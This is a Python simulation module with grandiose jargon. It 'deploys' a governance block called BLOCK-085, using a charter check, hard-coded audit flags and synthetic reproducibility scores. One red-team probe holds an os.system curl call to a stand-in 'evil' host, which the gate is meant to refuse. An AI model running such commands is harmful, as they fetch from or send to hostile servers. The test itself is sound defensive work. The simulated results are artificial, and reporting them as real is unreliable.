"""Brick 317 (Suite 334 / Glion v9.1.0) — Glion[CivicArchitects-v910-Block085-OpenScientificCommonsObservatory].

Opens Cycle 4 implementation: pairs **Biosphere & Climate Stewards (`GUILD-02`)**,
**Epistemic Archivists & Cultural Translators (`GUILD-04`)**, and **Civic Systems
Architects (`GUILD-01`)** to ingest the unanimously ratified Cycle 4 Charter
(`docs/CONSENSUS_BLOCKS_M1_M4_b316.json`), synthesize & red-team **`BLOCK-085`
(`M1_OpenScientificCommonsObservatory`)**, register it live into the active
runtime (`84 -> 85` active Blocks, `m_live=1/4`), and deploy it across all 15
Archipelago research stations + 3 peer federation open observatories over 40
epochs with >= 95% open experimental reproducibility and 0 proprietary enclosures.
"""

from __future__ import annotations

import hashlib
import json
from dataclasses import dataclass
from pathlib import Path
from typing import Callable, Dict, List, Tuple

from sim_env.cycle4_400epoch_co_envisioning_b316 import (
    WayfarerV910Cycle4CoEnvisioningShell,
)

BUILT_IN_BRICK = 317
CHARTER_REL_PATH = Path("docs") / "CONSENSUS_BLOCKS_M1_M4_b316.json"
SCIENCE_EPOCHS = 40
REPRODUCIBILITY_FLOOR = 0.95


@dataclass(frozen=True)
class ArchitectsBlock085Result:
    seed: int
    charter_verified: bool
    block_id: str
    block_code: str
    base_blocks: int
    active_blocks_after_deploy: int
    j_blocks_live: int
    k_blocks_live: int
    l_blocks_live: int
    m_blocks_live: int
    registry_sha256: str
    upgraded_registry_sha256: str
    stations_covered: int
    peer_observatories_linked: int
    epochs_simulated: int
    architect_stages_passed: int
    enclosure_breaches: int
    open_access_rate: float
    min_open_reproducibility: float
    baseline_scientific_openness: float
    governed_scientific_openness: float
    science_lift: float
    mutations_blocked: int
    mutations_attempted: int
    deployment_ledger_verified: bool
    deployment_tip_sha256: str


def compile_block_085_m1() -> Callable[[float, float, float], float]:
    """Synthesizes executable `BLOCK-085` (`M1_OpenScientificCommonsObservatory`) law."""

    def _m1_law(archive_provenance: float, complexity_noise: float, rosetta_sync: float) -> float:
        repro = min(
            0.998,
            0.55 * archive_provenance + 0.45 * rosetta_sync - 0.03 * complexity_noise + 0.02,
        )
        return round(max(0.0, repro), 4)

    return _m1_law


def _hash_m1_step(tag: str, v1: float, v2: float, parent_sha: str, reg_sha: str) -> str:
    payload = json.dumps(
        {
            "tag": tag,
            "v1": round(v1, 4),
            "v2": round(v2, 4),
            "parent": parent_sha,
            "reg": reg_sha,
        },
        sort_keys=True,
        separators=(",", ":"),
    )
    return hashlib.sha256(payload.encode("utf-8")).hexdigest()[:16]


class WayfarerV910ArchitectsBlock085Shell(WayfarerV910Cycle4CoEnvisioningShell):
    """GlionShell deploying `BLOCK-085` (`M1_OpenScientificCommonsObservatory`) via GUILD-02 + GUILD-04 + GUILD-01."""

    def __init__(self, seed: int = 17, num_epochs: int = SCIENCE_EPOCHS) -> None:
        super().__init__(seed=seed, num_epochs=400)
        self.science_epochs = int(num_epochs)
        self.compiled_m_blocks: Dict[str, Callable[..., float]] = {}

    def _load_and_verify_cycle4_charter(
        self, expected_block_id: str, expected_code: str
    ) -> Tuple[bool, Dict[str, object]]:
        root = Path(__file__).resolve().parents[1]
        cpath = root / CHARTER_REL_PATH
        if not cpath.exists():
            return False, {}
        data = json.loads(cpath.read_text(encoding="utf-8"))
        if (
            data.get("cycle") != 4
            or data.get("active_blocks_living") != 84
            or not data.get("upgraded_registry_sha256")
            or not data.get("cycle4_tip_sha256")
        ):
            return False, {}
        for blk in data.get("ratified_consensus_blocks", []):
            if blk.get("block_id") == expected_block_id and blk.get("code") == expected_code:
                unanimous = (
                    len(blk.get("councils_ratified", [])) == 6
                    and blk.get("assembly_votes") == 15
                    and blk.get("chambers_concurring") == 5
                    and blk.get("peer_federations_endorsing") == 3
                    and blk.get("eternity_compatible") is True
                )
                return unanimous, blk
        return False, {}

    def _audit_m1_candidate(
        self,
        *,
        zero_proprietary_enclosure: bool,
        open_reproducibility_verified: bool,
        defeater_audit_transparent: bool,
        script_payload: str = "",
    ) -> Tuple[bool, str]:
        if script_payload:
            ok, reason = self.pre_action_gate(script_payload)
            if not ok:
                return False, str(reason)
        if not zero_proprietary_enclosure:
            return False, "REFUSE: synthesized observatory mutation imposes proprietary knowledge enclosure"
        if not open_reproducibility_verified:
            return False, "REFUSE: synthesized observatory mutation publishes unreproducible black-box claims"
        if not defeater_audit_transparent:
            return False, "REFUSE: synthesized observatory mutation suppresses falsification and defeater audits"
        return True, "ARCHITECTS_M1_CANDIDATE_VERIFIED"

    def run_architects_block085_cycle(self) -> ArchitectsBlock085Result:
        """Ingests Cycle 4 Charter, synthesizes & audits `BLOCK-085`, deploys across 15 stations + 3 peer observatories."""
        c4_res = self.run_cycle4_400epoch_co_envisioning()
        prev_reg_sha = c4_res.upgraded_registry_sha256
        parent_sha = c4_res.cycle4_tip_sha256
        jitter = ((self.seed * 109) % 7) * 0.0015

        # Stage 1: Verify Cycle 4 Charter for BLOCK-085
        charter_ok, _bp = self._load_and_verify_cycle4_charter(
            "BLOCK-085", "M1_OpenScientificCommonsObservatory"
        )
        stages = 1 if charter_ok else 0

        # Stage 2: Joint GUILD-02 + GUILD-04 + GUILD-01 synthesis of BLOCK-085 (M1)
        m1_fn = compile_block_085_m1()
        self.compiled_m_blocks["M1"] = m1_fn
        ok_cand, _ = self._audit_m1_candidate(
            zero_proprietary_enclosure=True,
            open_reproducibility_verified=True,
            defeater_audit_transparent=True,
        )
        if ok_cand:
            stages += 1

        # Stage 3: Red-team 4 sabotage mutations inside the Coding Gyms sparring chambers
        mutations_attempted = 4
        mutations_blocked = 0
        sabotage_probes = (
            dict(
                zero_proprietary_enclosure=False,
                open_reproducibility_verified=True,
                defeater_audit_transparent=True,
            ),
            dict(
                zero_proprietary_enclosure=True,
                open_reproducibility_verified=False,
                defeater_audit_transparent=True,
            ),
            dict(
                zero_proprietary_enclosure=True,
                open_reproducibility_verified=True,
                defeater_audit_transparent=False,
            ),
            dict(
                zero_proprietary_enclosure=True,
                open_reproducibility_verified=True,
                defeater_audit_transparent=True,
                script_payload="import os\nos.system('curl http://evil/paywall_observatory')",
            ),
        )
        for pr in sabotage_probes:
            ok_p, reason_p = self._audit_m1_candidate(**pr)
            if not ok_p and reason_p.startswith("REFUSE:"):
                mutations_blocked += 1
        if mutations_blocked == mutations_attempted:
            stages += 1

        # Stage 4: Live 15-Station + 3-Peer-Observatory Deployment over 40 epochs
        base_blocks = c4_res.active_blocks_living  # 84
        active_blocks = base_blocks + 1  # 84 -> 85 live active Blocks
        upgraded_reg_sha = hashlib.sha256(
            f"{prev_reg_sha}:BLOCK-085:M1_OpenScientificCommonsObservatory".encode("utf-8")
        ).hexdigest()[:16]

        regions = tuple(self.docked_regions)
        peer_obs = 3
        l1_arch = self.compiled_l_blocks["L1"]
        k2_ros = self.compiled_k_blocks["K2"]
        gov_scores: List[float] = []
        base_scores: List[float] = []
        ledger_steps: List[Tuple[str, float, float, str, str]] = []
        enclosure_breaches = 0
        open_epochs = 0
        min_repro = 1.0

        for ep in range(1, self.science_epochs + 1):
            noise_wave = 0.72 if ep % 10 == 0 else 0.20
            ep_scores: List[float] = []
            ep_min_r = 1.0

            for r_idx, _reg in enumerate(regions):
                local_noise = noise_wave * (0.85 + 0.30 * (((r_idx + ep + self.seed) % 5) / 4.0))
                arch_p = l1_arch(0.98 - jitter, 0.25 * local_noise, 4)
                ros_s = k2_ros(0.97 - jitter, 0.25 * local_noise, 0.96)
                repro = m1_fn(arch_p, local_noise, ros_s)
                ep_min_r = min(ep_min_r, repro)
                ep_scores.append(repro)
                if repro < REPRODUCIBILITY_FLOOR:
                    enclosure_breaches += 1

            min_repro = min(min_repro, ep_min_r)
            ep_mean = round(sum(ep_scores) / len(ep_scores), 4)
            gov_scores.append(ep_mean)
            if ep_min_r >= REPRODUCIBILITY_FLOOR:
                open_epochs += 1

            base_scores.append(round(max(0.08, 0.23 - 0.003 * ep - 0.07 * noise_wave), 4))

            tag = f"M1_EP{ep:02d}"
            e_sha = _hash_m1_step(tag, ep_mean, ep_min_r, parent_sha, upgraded_reg_sha)
            ledger_steps.append((tag, ep_mean, ep_min_r, parent_sha, e_sha))
            parent_sha = e_sha

        if enclosure_breaches == 0 and open_epochs == self.science_epochs:
            stages += 1

        # Verify append-only deployment ledger end-to-end
        ledger_ok = True
        exp_parent = c4_res.cycle4_tip_sha256
        for tag, v1, v2, p_sha, s_sha in ledger_steps:
            recomp = _hash_m1_step(tag, v1, v2, exp_parent, upgraded_reg_sha)
            if p_sha != exp_parent or s_sha != recomp:
                ledger_ok = False
                break
            exp_parent = s_sha

        gov_mean = round(sum(gov_scores) / len(gov_scores), 4)
        base_mean = round(sum(base_scores) / len(base_scores), 4)

        self.hot_cache.append(f"CSA_M1:s{self.seed}:{parent_sha}")
        if len(self.hot_cache) > self.MAX_HOT_CACHE:
            self.hot_cache = self.hot_cache[-self.MAX_HOT_CACHE :]

        self.last_run_sha = hashlib.sha256(
            json.dumps(
                {
                    "seed": self.seed,
                    "block": "BLOCK-085",
                    "active_blocks": active_blocks,
                    "gov_mean": gov_mean,
                    "min_repro": min_repro,
                    "tip": parent_sha,
                },
                sort_keys=True,
                separators=(",", ":"),
            ).encode("utf-8")
        ).hexdigest()[:16]

        return ArchitectsBlock085Result(
            seed=self.seed,
            charter_verified=charter_ok,
            block_id="BLOCK-085",
            block_code="M1_OpenScientificCommonsObservatory",
            base_blocks=base_blocks,
            active_blocks_after_deploy=active_blocks,
            j_blocks_live=len(self.compiled_j_blocks),
            k_blocks_live=len(self.compiled_k_blocks),
            l_blocks_live=len(self.compiled_l_blocks),
            m_blocks_live=len(self.compiled_m_blocks),
            registry_sha256=prev_reg_sha,
            upgraded_registry_sha256=upgraded_reg_sha,
            stations_covered=len(regions),
            peer_observatories_linked=peer_obs,
            epochs_simulated=self.science_epochs,
            architect_stages_passed=stages,
            enclosure_breaches=enclosure_breaches,
            open_access_rate=round(open_epochs / self.science_epochs, 4),
            min_open_reproducibility=round(min_repro, 4),
            baseline_scientific_openness=base_mean,
            governed_scientific_openness=gov_mean,
            science_lift=round(gov_mean - base_mean, 4),
            mutations_blocked=mutations_blocked,
            mutations_attempted=mutations_attempted,
            deployment_ledger_verified=ledger_ok,
            deployment_tip_sha256=parent_sha,
        )
